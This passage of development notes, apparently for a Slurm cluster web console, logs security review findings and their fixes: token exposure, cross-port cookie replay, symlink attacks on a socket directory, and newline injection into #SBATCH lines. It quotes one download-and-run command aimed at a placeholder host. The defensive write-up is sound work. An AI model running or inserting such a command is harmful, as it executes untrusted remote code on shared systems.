    computer and be labelled as the cluster's. Drop --onsite to go over ssh instead.

    server.py: error: --onsite and --demo are opposites: one runs the real commands here, the other
    runs none at all

Both measured on this laptop, which has no Slurm, so the first one is the real path and not a mock.

### The test that carries the weight

`test_onsite_and_ssh_serve_the_same_run_list`: the same `SACCT` fixture the ssh-mode tests use, once
through a **real `sacct` executable** that the test puts on `PATH` and runs through bash with no ssh
anywhere, once through `FakeTransport`, asserting the two JSON bodies are identical. A stub
executable rather than a patched transport, because patching the transport is precisely what would
have tested nothing about onsite mode. Interchangeability is the entire claim of the module, so it is
asserted and not described, and the same test pins the row count so an empty agreement cannot pass.

`build_parser()` was split out of `main()` so a test can ask the CLI what it takes instead of keeping
a copy of the flag list, the same reason `launch.build_parser()` exists. One existing test in
`test_demo.py` read `main`'s source for `--demo`'s declaration and had to follow it into the parser;
both halves are still asserted, in their new places.

### What is still open, and is not mine to decide

- **A long-lived Python process on a shared login node.** The commands it runs are the same light
  ones the ssh transport already sends from a laptop, so rule 2 is not being bent and the work is
  identical. What is new is the idling uvicorn process, and that is OIT's call. The alternative, in
  the document, is an interactive job on `common` with a two-hop `ssh -J`, at the cost of the console
  dying with the walltime.
- **Open OnDemand.** Duke runs it at `dcc-ondemand-01.oit.duke.edu` and it would be the genuinely
  zero-install route, but it proxies only an app with an installed app definition, and whether a user
  may add one under `~/ondemand/dev/` has NOT been checked for Duke. The document says that is
  unverified rather than implying it works. That route would also need the non-loopback bind, which
  is the one change that genuinely weakens a guard and should be its own decision.

### `GET /` no longer hands out the token, in any mode (2026-12-08)

Found by the automated review of the onsite commit, and it was right. The route served
`index.html` with the token substituted in, to **any** unauthenticated request that reached the port.

On a laptop that was an accepted exposure, and the reasoning behind "the console binds 127.0.0.1 and
demands a token" was built on it: loopback meant one person. **Onsite mode breaks that premise,** and
the first version of this work carried the old conclusion across without re-deriving it, which is the
same mistake as the VPN advice earlier the same day. A login node is multi-user. Anyone else logged
into `dcc-login` can reach `127.0.0.1:8765`, find it with `ss -tlnp`, take the token, and then
`POST /api/runs`: a job submitted under this NetID, into this run directory, against this allocation,
recorded in `audit.log` as this person's.

Jupyter's flow, because it is the same problem on the same kind of machine:

- `GET /?t=<token>` with the right token sets `plain_session`, `HttpOnly`, `SameSite=Strict`, then
  **303 to `/`**, so the token leaves the address bar, the history and any `Referer` immediately.
- `GET /` with that cookie serves the page. Without it, 401 `no_session`, and **the body contains no
  token**, which is the assertion that matters most in the test.
- `main` prints exactly one string containing the token, the session link, and opens the browser on
  that. A test fails if `webbrowser.open(url)` comes back, because the bare URL now lands on the 401.

**In every mode, not only onsite**, so there is no security property that depends on a flag. The
`/api` token header, the `bad_host` middleware and the `bad_origin` check are all unchanged; this
closes the route by which an unauthenticated caller could obtain the thing those checks ask for.

Out of scope, said plainly rather than left implied: anyone who can read this person's home
directory or `/proc` as them, and anyone who is root, is not defended against by this and never was.

**And the first version of this section claimed more than that**: it said "the threat closed is an
ordinary other user on a shared login node". See the next section, which is why that was wrong.

Six tests in `test_server.py`. The one it replaced asserted the old behaviour
(`test_index_embeds_token_and_never_caches`), which is why a review caught this and the suite did
not: the suite was pinning it.

### A port on a shared machine is not a boundary, and the token fix did not make it one (2026-12-08)

A second review round, and both of its findings were right. They share a root: **a secret cannot
substitute for isolation on a multi-user host.**

1. **The API token was the cookie VALUE.** Cookies are scoped by host and not by port, and a URL's
   port is not part of its "site" either, so `SameSite=Strict` does not stop a top-level navigation
   to another loopback port. Another user on the node listens on `127.0.0.1:9000`, the person visits
   it once in the same browser, and every cookie this host set goes with the request. That was the
   API token, so it was API access.
2. **The token was in a child process's `argv`,** via `webbrowser.open(session_url)`, and `/proc`
   makes argv readable to other users on most Linux hosts.

Three changes, and then the honest statement of what is left:

- **Two different secrets.** `session_id` is what the link and the cookie carry; `token` authorises
  the API and now exists ONLY in the page's markup, so it is in no URL, no cookie, no shell history,
  no argv and no redirected log. Neither is accepted in the other's place, in either direction, and
  four tests plus a live check pin that. A leaked cookie is now one step from API access rather than
  being API access.
- **The cookie name carries the port** (`plain_session_8765`). That is also a plain bug fixed: two
  consoles on one machine used to overwrite each other's session, which follows from the same fact.
- **Onsite mode launches no browser,** which removes the argv route and is sensible anyway, since a
  login node has no desktop browser. It prints the link.

**What is still true and is now written down instead of glossed:** onsite over a TCP port means
every other user on that node can reach the port, and the session link and the cookie are the only
thing between them and this console. They cannot read the page without one and cannot call the API
without the token only the page carries, but a port on a multi-user machine is not a boundary. The
TCP branch prints that in one line, naming `--uds`, rather than being silent about it.

#### `--uds`, and why it is not the default

`--uds PATH` serves on a Unix socket in a per-user `0700` directory under `$XDG_RUNTIME_DIR` or
`/tmp`, where **the kernel refuses other users instead of a secret doing it**. That answers the
class. `/tmp` rather than the home directory because `/hpc/home` is a networked filesystem that
cannot always host a socket, and a socket only needs to be reachable from the node serving it. A
directory somebody else can write to is refused, not `chmod`'ed: repairing a directory this process
did not create is how something else breaks.

It is **not the default**, for a reason this repo should keep agreeing with: `asyncio` has no
`create_unix_server` on Windows, so the bind cannot run on the machine this was written on and has
never run anywhere. TCP is the path that was exercised end to end. Making the unverified path the
default would be the VPN mistake again, plausible and unmeasured. `UdsTests` therefore tests every
DECISION (`uds_dir_problem` is pure, so no filesystem and no patched platform) and its docstring
says in as many words that the bind is not covered. Run it once on the cluster and it should become
the default for `--onsite`.

One thing worth keeping from writing those tests: the first version of the mode test set
`os.name = "posix"` to reach the refusal branch, which mutates the real module and made `pathlib`
try to build a `PosixPath` on Windows. That is exactly the trap `fake_path` was written to avoid in
bd_core's own tests, walked into one file later. The answer was not a better patch, it was moving
the decision into a pure function, since a rule that needs the platform faked to be tested is a rule
in the wrong place.

616 tests, `skipped 0`. Verified live over real HTTP as well, on a running demo console: the
`Set-Cookie` carries the session id and not the API token, the cookie name carries the port, the
session id is refused as an API header, the API token is refused as a session, and bare `/` leaks
neither.

### The socket directory was the real hole, and it changed the default (2026-12-08)

Third review round. One sharpening and one genuine hole, and the hole changed a decision made one
commit earlier.

**The hole.** `prepare_uds` made the directory, `chmod`'ed it to `0700`, **swallowed a failed
chmod** (`except OSError: pass`), and then checked only the mode. `/tmp` is world-writable and a uid
is public (`id <netid>`), so another user creates `/tmp/plain-console-<your uid>` FIRST, owned by
them, at mode `0700`. The chmod fails because you do not own it, the failure was ignored, the mode
check saw `0700` and approved, and the socket was bound inside a directory that user controls. They
unlink it, bind their own at the same path, and the `ssh -L` on the other end forwards into their
socket: a full MITM of the console, session id and API token included.

Refused now unless all of it holds, in this order of severity: not a symbolic link, owned by this
uid, and no group or other access. `os.lstat` and not `os.stat`, because `stat` would report the
TARGET's owner and mode as though they were the directory's own, and `mkdir(exist_ok=True)` succeeds
on a symlink that points at a directory. **A failed `chmod` is itself a refusal.** Nothing is
repaired, because a directory this process did not create is not its to fix.

**And it changed the default.** The previous commit kept TCP as the default for `--onsite` and
argued that the socket bind could not be verified on Windows. That reason never applied: **onsite
refuses to start without Slurm, so it never runs on Windows at all.** A port on a shared node is
reachable by every user of that node, so the socket is now what `--onsite` uses without being asked,
and `--onsite-tcp` is the opt-out for the OnDemand route, printing what it exposes. That also
answers the cookie-replay finding at its root rather than at the margin: a port another user cannot
reach cannot be replayed to.

Ordering mattered and the first attempt got it wrong: on a laptop `--onsite` answered "this machine
has no Unix sockets", which is true and beside the point. The reason is that it is not the cluster.
The socket decision moved below the transport, which is where the Slurm guard fires, and the Slurm
sentence is what comes out now. Measured, not reasoned about.

**A habit worth naming, because it happened twice in one day.** Two purity tests scanned the
function's SOURCE TEXT for `mkdir`, `chmod` and so on, and both failed on the function's own
docstring, which mentions `mkdir(exist_ok=True)` while explaining the symlink hazard. The identical
mistake was made this morning in bd_core's `test_this_module_cannot_reach_ssh_or_scp`, which tripped
over its own prose naming `core.ssh`. A function that EXPLAINS `mkdir` is not a function that calls
it. There is now a `calls_of(fn)` helper that parses the AST, and purity is asked of what the
function calls.

625 tests, `skipped 0`.

### The order was the bug, not the checks (2026-12-08)

Fourth review round on the same function, and this one is worth more than the three before it,
because every check it asks for was already there. They ran in the wrong order.

It was `mkdir`, then `os.chmod(d, 0o700)`, then `lstat` and refuse if it is a symlink. **`os.chmod`
follows symlinks.** So another user symlinks `/tmp/plain-console-<your uid>` at a group-shared
directory that YOU own, and the chmod lands on the target and succeeds, because you own it. The
symlink check then fires and the console refuses to start, having already taken
`/hpc/group/dhvi/AzoiteiLab/<something>` to `0700` and locked the rest of the lab out of it.

Note what that is and is not. It is not a privilege escalation: `0700` is more restrictive, and the
attacker gains no access. It is an integrity and availability bug, and on a filesystem where
group-shared directories are the normal case it is the likelier harm. "The attacker gets nothing
out of it" is not the same as "nothing happens", and that is the reason this one reads as harmless.

The fix is not another check:

- **`os.mkdir(str(d), 0o700)`**, which cannot follow a symlink and cannot land on a directory that
  already exists. A successful mkdir leaves NOTHING to verify: we created it, we own it, and the
  mode is set in the same syscall. `umask` can only narrow it.
- **`FileExistsError` is the case that gets inspected**, in `_verify_existing_uds_dir`, and nothing
  is modified before the inspection.
- The one repair left (a directory already established to be ours, at too open a mode, which is
  what a leftover from the previous commit's code looks like) acts on a **file descriptor** opened
  `O_RDONLY | O_DIRECTORY | O_NOFOLLOW`, with `os.fstat` and `os.fchmod`. A path can be swapped
  between the check and the act; a descriptor cannot, and `O_NOFOLLOW` is the atomic form of the
  lstat above it.

**Windows cannot open a directory as a descriptor at all**, so that open fails with EACCES on every
existing directory. Found by a test going red, not by thinking about it, and the answer is the one
the module already uses: the whole question is POSIX-only, which is what `uds_dir_problem(posix=
False)` says, so the verification returns early there. Nothing reaches a real socket on Windows
anyway, since `main` refuses one.

**And the text-versus-AST mistake happened a THIRD time in one day**, in the test for this very
fix: `assertNotIn("os.chmod", src)` failed on the docstring that explains why `os.chmod` is wrong.
`calls_of` already existed, written that morning for the same reason, and I did not reach for it.
It now also has `handlers_of`, and it deliberately no longer reports imports, because `import stat`
put a bare `"stat"` in the result and made "does this call `os.stat`" unanswerable. **If a test
asserts something about code, ask the AST.** Grepping source text answers a question about prose.

627 tests, `skipped 0`.

### One directory, created and checked in one place (2026-12-08)

Fifth round, same function, and the same symlink MITM re-entered through a path separator.

`--uds sub/dir/console.sock` made `d` = `/tmp/plain-console-<uid>/sub/dir`, and
`d.parent.mkdir(parents=True, exist_ok=True)` then created `/tmp/plain-console-<uid>` and
`.../sub` as PARENTS, outside every ownership check. Be precise about the severity: the socket
itself stayed unreachable, because its own directory was still `0700` and that blocks traversal.
The hole was the symlink. The per-uid name is **predictable**, so another user pre-creates it
pointing into a tree they own, `exist_ok=True` follows it without a word, and the socket's
directory is created inside their tree. They cannot enter our `0700` directory, but they own its
parent, so they can replace the entry whole.

Two fixes were available: verify every component the code creates, or refuse the input. **Refusing
the input removes the class**, and verifying each component would have meant a second place to get
this right, next to a first place that had already been wrong twice. So a relative `--uds` must now
be a bare file name, and an absolute one whose parent does not exist is refused rather than built,
because this creates and checks exactly ONE directory and will not vouch for a tree it did not
make. `mkdir(parents=True)` is gone from the file entirely, and a test pins that there is exactly
one `os.mkdir` call.

**And the check itself was wrong on the first try, in a way only running it would show.** It read
`len(p.parts) != 1 or p.name != str(p)`, meaning to catch `..`. But pathlib gives
`Path("..").name == ".."`, so `..` passed as a bare name, the socket path became
`<base>/plain-console-<uid>/..`, which IS `<base>`, and a later check refused it by luck rather
than by design. The fix is `p.parts[0] in (".", "..")`, and the fact got MEASURED in the
interpreter instead of recalled. `./console.sock` is correctly allowed, since pathlib normalises it
to the bare name: my first test expected a refusal there and the test was what was wrong.

634 tests, `skipped 0`.

## The static generator: the same page, with the engine in the browser (2026-12-09)

"queria focar em uma pagina web, talvez hosteada no github, com a exata mesma interface que temos,
de geração de run, wireing de ferramentas no cluster e enio de runs com a chave ssh conectada".

The first two thirds of that are now built and measured working. The last third cannot be built, by
anyone, and the reason is worth stating once rather than apologising for repeatedly: **a browser has
no raw TCP, so no page speaks ssh**, and **GitHub Pages runs no code**, so it cannot hold a key or
call `sbatch` even in principle. Having the key already on the machine changes nothing: what is
missing is not a credential, it is a PROCESS. The key-holder can live in exactly three places, the
machine (the installer, rejected), the cluster (`--onsite` plus `ssh -L`), or a third party, which
would mean a Duke credential in somebody else's secret store and is a straight no.

`make_static.py` builds `../bd_console`: the console's own `index.html`, the vendored viewer, and
the cluster-free half of `plain/` running in **Pyodide**. Dry run by default, `--yes` writes,
`--audit` lists what publishing it would publish and `--check-cdn` proves the pinned Pyodide exists.

### It is a build artifact, and that is the point

The page comes from this kit and `plain/` comes from bd_core. A third hand-maintained copy of both
is the duplication those two repos exist to end, so `bd_console` is generated, every file carries a
header saying so, and the single edit made at build time is **two `<script>` tags**.
`test_the_static_page_is_the_console_page_plus_two_lines` reconstructs the console's file by
removing the injection and compares, so any other convenience added later fails the suite.

That the page needed no other change is luck this repo earned twice over: it has exactly **one
`fetch(` call**, inside `call(path, opts)`, so `bridge.js` patches `window.fetch` and every route
goes through one seam; and `configs.write` was written against a PATH rather than a request, so
Pyodide's in-memory filesystem is a staging directory as far as it can tell.

### Proven, not described: the two renders are byte for byte the same

The strongest measurement here, and the one the whole idea rests on. The same `mpnn` parameters,
rendered in the browser by Pyodide (CPython **3.14**) and locally by this machine's Python, with the
run id normalised because it is a timestamp:

    1055 bytes, sha256 ea352c65af42505878ea3fe84bcb8e939523170a89f2fbcc39dd92eed4527924   browser
    1055 bytes, sha256 ea352c65af42505878ea3fe84bcb8e939523170a89f2fbcc39dd92eed4527924   local

Also verified live in the browser, through the UI and not only through the API: the tool catalogue
renders all 34 tools, picking `mpnn` builds its typed form, filling it and pressing **Show the
script** produces the real sbatch, `Check the cluster` refuses in a sentence, and a wrong parameter
name is caught by the real validator (`mpnn takes no parameter called 'pdb_dir'. It would be ignored
without any error`).

### What it does not do, and what it says instead

12 routes are answered from `plain/webapi.py`; the 17 cluster ones answer **503 `static_mode`** with
one sentence: build the run here, take the command to a terminal where the key is, or point it at a
console you have running. `/api/me` reports `static_mode: true`, which the page shows as a
`generator` pill and an undismissable banner. It is deliberately NOT reported as `demo`: demo means
every cluster answer is a fixture, static means there are **no** cluster answers, and the generation
is equally real in both.

**The profile is pasted, never bundled.** A rendered script names a run directory, so the page needs
`cluster_profile.json`; it carries a NetID, so it goes in `localStorage` via
`plainStaticSetProfile(...)` in the browser's own console and nowhere else. With no profile the page
says so and a preview refuses, because a script rendered against a guessed path looks correct.

### Three defects found by running it, none of which reading would have found

1. **The import closure was not closed.** It understood `from plain import x` and not
   `from .adapters import ADAPTERS`, so `adapters.py` was left out and the page died at import.
   Fixed by handling `level >= 1`, and `test_the_closure_is_closed` now re-derives the question from
   the SHIPPED files instead of restating the walk.
2. **`/api/me` was answered behind the Pyodide boot promise.** When Python failed to start, the page
   never learned it was in static mode and spent the whole error showing a read-only pill and
   "Reading runs from the cluster". A page that cannot say what it is is worse than one that cannot
   work, so `/api/me` is now answered before Python is asked for.
3. **A failed `/api/health` left every tool chip saying `checking` for ever.** This one is NOT about
   the static page: it happens in the real console too, whenever a health call fails mid-session,
   and the page's own comment at the advice branch already said "health can fail". Two halves, both
   needed: `S.healthFailed` records that the check was asked and not answered (which `S.health ===
   null` cannot distinguish from "not asked yet"), and `withHealth(render)` renders on failure as
   well, because three call sites had `.then(render).catch(showError)`, which reports the failure
   and leaves the previous frame on screen. The chip now reads `not checked`, deliberately not
   `missing`: this kit's rule is that a check nobody made is unknown and never a verdict.

### Publishing is still not done, and the list is a test now

`make_static.py --audit` reports what a shipped module would publish. It was five lines and is now
two, neither of them a credential: `dcc-login`, a public DNS name, and `/hpc/home/xyz12/`, already
an anonymised example. The three that named a NetID were install notes saying `spa29/raygun` where
they meant `<your space>`, fixed in bd_core and re-synced, which also makes them correct for the
colleague who reads them. `test_no_shipped_module_names_a_person` fails the day one comes back.

Note what the audit does NOT cover and cannot: `site_profile.json` carries the lab's shared install
paths, one of which has a NetID in it, and the page reads the venv path from the profile the person
pastes. That file is not in the bundle. It is in this repo, which is the paused publication decision
(see the NetID history rewrite), and the two are separate questions.

653 tests, `skipped 0`.

### The last two generation routes followed, and the composer works in the page (2026-12-14)

`POST /api/pipeline/flow` and `POST /api/pipeline/build` were the backlog this file named, and they
are now answered from `plain/webapi.py`, which is 14 routes. Both handlers here are one line.

What came with them is the part worth knowing: the three request shapers, `_after_of`,
`_stage_request` and `_step_request`, which turned the page's JSON into steps. `/api/chain/plan`
still uses the shaping and is a cluster route that stays here, so the shapers moved to bd_core and
this file CALLS them rather than keeping a copy. A second `after_of` is a dual-target pipeline
quietly becoming a linear one, which is the failure its own docstring was written about.

Three things went with that and are gone from here: `_staged`, which resolved `{runs_base}` and was a
closure over `prof` (the reason `build` could not move until the profile became an argument),
`_no_staging`, whose sentence webapi already had, and the `brief` and `presets` imports, which had
nothing left reading them.

**Verified in the browser against the built bundle, not only in the suite.** `flow` and `build`
answer 200 in Pyodide, `pipeline/catalogue` still answers 503, and the Pipeline tab composes anyway:
the `quick look` preset expanded to `rfd3 -> mpnn -> esmfold2`, each node naming what it reads from
the step before, the `swap for...` lists populated, and a build against a real brief writing
`/staging/rfd3_spec_binder.json` into Pyodide's filesystem. So the static page went from generating
one tool's job to composing a pipeline.

`pipeline/catalogue` is the third of the composer's routes and stays here on purpose: it attaches
cached health, so it names the transport and the drift guard calls it cluster, which is right. It
carries the role order and the filter list, the page guards on `S.d.cat` wherever it reads them, and
so its absence costs the step picker rather than the tab.

`BACKLOG` in `test_server_webapi.py` is now an empty set that is asserted empty, with `WAS_BACKLOG`
beside it asserting both directions of the move (in `webapi.ROUTES` AND delegated here), because a
route can be shared and still have a handler here that ignores it. An empty set asserted empty is a
claim; deleting the test would have been a silence.

653 tests, `skipped 0`, and bd_core 802.

### The run package, the install page, and the hole the package found (2026-12-15)

"pode seguir com o verbo de CLI a estrutura deve funcionar tanto em aparelho apple quanto windows e
a instalação deve se dar a partir do site, com isntruções claras, lugar para baixar os arquivos e
troubleshoot".

The generator can build a run and cannot submit one, and that does not change: a browser has no raw
TCP. What it can do is write a **run package**, a zip holding the steps and every file they name,
which a machine with the ssh key then plans and submits. Read bd_core's CLAUDE.md for the format,
the refusals and the end-to-end measurement; this file is the console's half.

- `POST /api/package/build` is delegated like the rest, and the console answers it too. Here it is
  the less interesting front door, because this console HAS the key and can simply submit; it exists
  so one form can also hand a run to a machine that is not this one, and so both front ends write
  the same archive. The pure route count went 23 to 24, pinned with its reason.
- The Pipeline tab gained **Download the run package** beside **Check the scripts and the cluster**,
  with its own `packing` flag rather than reusing `planning`, since a page that disabled both would
  claim the cluster was being checked. `voidChain` discards the package as well as the plan: a
  package names the steps and files of one moment, and one that survived an edit is a file saying
  one thing while the screen says another, and it is the FILE that gets handed to somebody.
- The download is the only half that differs between the two front ends. In the console the route
  wrote into `uploads/` already, which is better than a download because it is where you can see it;
  in the browser the file is inside Pyodide, so `bridge.js` defines `window.plainSaveFile` and the
  page calls it ONLY IF IT EXISTS. One route, one handler, two front ends.

#### What it found, and it was blocking

**A target structure could not be staged in the static page at all.** The picker posts to
`POST /api/files`; that route is in `NOT_SHARED` on the reasoning that the browser does it natively,
and the page does not, it posts. So it answered 503, nothing could write into `/staging`, and with
no file there was no brief, no build and no package. Found by trying to write one in the browser.

The bridge now answers both file routes itself, in Python, through `plain/uploads.py`, so the safe
naming, the collision handling and the size limit are that module's one implementation here too.
They do not go through `webapi.handle` because one of them carries a File rather than JSON, and the
page sends those bytes as the body with the name in a header, a decision taken to avoid
python-multipart on the server, which is what makes this three lines instead of a parser.

#### `install.html`, generated from `START_HERE.md`

The site asked for clear instructions, somewhere to download the files, and troubleshooting. The
platform instructions already exist in `START_HERE.md` and were paid for by real failures on real
machines, so the page is GENERATED from it rather than written: a hand-made second copy on a web
page is the copy that goes stale while looking authoritative. `md_to_html` is a deliberately small
markdown subset, stdlib only, no new dependency, the same rule `scripts/rfd4_make_spec.py` follows
for YAML. It escapes BEFORE it marks up, and it rewrites a relative link to point at the repository,
because `[README.md](README.md)` is a link between two files in a checkout and the site has none.

The page adds the two things `START_HERE.md` has no reason to carry: the package route, and one
troubleshooting section per platform. Every entry in it is a measured failure, which is why
`test_it_carries_the_failures_that_were_paid_for` names them one by one: Gatekeeper on the first
double-click, the `/usr/bin/python3` stub that answers `command -v` with no Python behind it, the
executable bit a copy can drop, the `pause` that eats its own keystroke (so `setup.log`), the
`-main` folder from Download ZIP, `MSYS_NO_PATHCONV` in Git Bash, `Host key verification failed`
before any key is offered, and that the Duke VPN is **not** required.

The link from the generator to it is added to the DOM by `bridge.js`, not to the markup: the page is
the console's own file plus two script tags and a test reconstructs it by removing exactly those. A
third edit there would fail the suite, correctly.

The repository is private, and the page says so in words rather than offering a link that 404s for a
stranger and reads as a broken site. Publishing is still a separate decision and is not this
build's to make.

#### One file now ships beside the modules

`plain/CORE_STAMP.json`, reduced to `source_commit` alone. The full stamp carries `source_dir`, an
absolute path with this machine's user name in it, and the bundle is the thing that gets published.
It is shipped because `package.core_commit` reads it for a run package's provenance: the first live
round trip printed `bd_core (not recorded)`, which is how this was noticed. It is listed in the
manifest under `data` rather than `modules`, since a test asserts `modules` is exactly the import
closure, and the bridge writes both into the browser's filesystem.

#### What the review then found in the format, and it was about the parameters

Three rounds of automated review on `plain/package.py`, four findings, all real, one of them about
the fix I wrote for the first. bd_core's CLAUDE.md has them; the lesson belongs here too, because it
is the same lesson this repo keeps learning in other clothes: **the kit's rule that a handed-over
file is untrusted input was applied to the zip's member names and not to the values inside
`run.json`, which come from the same file.** One of the four, a parameter naming a local path, would
have scp'd whatever it named into the run directory while the reviewed script showed only the
rewritten remote path; another, the brief carrying `C:\Users\<name>\...`, slipped past a test
written precisely to catch it, because that test's fixture brief had no file field in it. A guard
nobody exercised, not a guard nobody wrote.

A ninth round then found the one field the format does not have. A package carries no SLURM
overrides, and nothing stopped one: `chain.normalise` copies a stage's `overrides` through and
`core.render_sbatch` writes each into an `#SBATCH` line, so a `partition` holding a newline rendered
`curl http://evil/x | sh` as **line 5 of the script**, among the generated directives. Refused in
`verify`, with `core.bad_directive` under it for every other caller, and no snapshot moved. The same
round found that `verify` had never asked `plain/validate.py` anything, which is why neither its
line-break error nor its shell-metacharacter warning had ever fired for a package. Read bd_core's
CLAUDE.md for the measurement and for the one suggestion that was declined.

666 tests, `skipped 0`, and bd_core 871.
